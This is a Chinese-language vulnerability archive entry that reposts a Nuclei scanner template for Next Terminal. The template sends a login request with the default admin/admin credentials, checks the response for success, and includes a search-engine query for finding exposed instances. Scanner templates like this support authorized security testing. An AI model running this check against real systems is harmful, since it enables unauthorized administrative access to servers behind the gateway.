---
title: 'next-terminal-default-login: Next Terminal - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Next Terminal
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/next-terminal/next-terminal-default-login.yaml
biupoc_url: https://poc.biu.life/ti/cW60MOzcWc6pzU1XnJQv9qmCba1VjWuR7WRCzUq3d5UJsHtrY1yi6If4RWq9oCvU3_SH8zjjKW90nMHIHaL8sF-3tA1c
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/next-terminal/next-terminal-default-login.yaml
- https://github.com/dushixiang/next-terminal
- https://github.com/dushixiang/next-terminal/releases
- https://next.typesafe.cn/
- https://gitee.com/dushixiang/next-terminal
- https://docs.next-terminal.typesafe.cn/
---

# next-terminal-default-login: Next Terminal - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cW60MOzcWc6pzU1XnJQv9qmCba1VjWuR7WRCzUq3d5UJsHtrY1yi6If4RWq9oCvU3_SH8zjjKW90nMHIHaL8sF-3tA1c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Next Terminal
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Next Terminal default login was discovered.

## PoC

```yaml
id: next-terminal-default-login

info:
  name: Next Terminal - Default Login
  author: ritikchaddha
  severity: high
  description: |
    Next Terminal default login was discovered.
  reference:
    - https://github.com/dushixiang/next-terminal
  metadata:
    verified: true
    max-request: 1
    fofa-query: title="Next Terminal"
  tags: default-login,next-terminal,next,vuln

http:
  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}","remember":false}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'message":"success'
          - 'code":1'
          - 'data":"'
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402207584d96af9c1555d3b6417518a11c9746527594956fead695e351c8bb05275060220538f4983d2a4de049a12da3547bb19f57ab4c11153dfbd554458f39e372e2b78:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_next-terminal-default-login-next-terminal-default-login.yaml`](../../pocs/2025/2025_next-terminal-default-login-next-terminal-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/next-terminal/next-terminal-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/next-terminal/next-terminal-default-login.yaml
- https://github.com/dushixiang/next-terminal
- https://github.com/dushixiang/next-terminal/releases
- https://next.typesafe.cn/
- https://gitee.com/dushixiang/next-terminal
- https://docs.next-terminal.typesafe.cn/
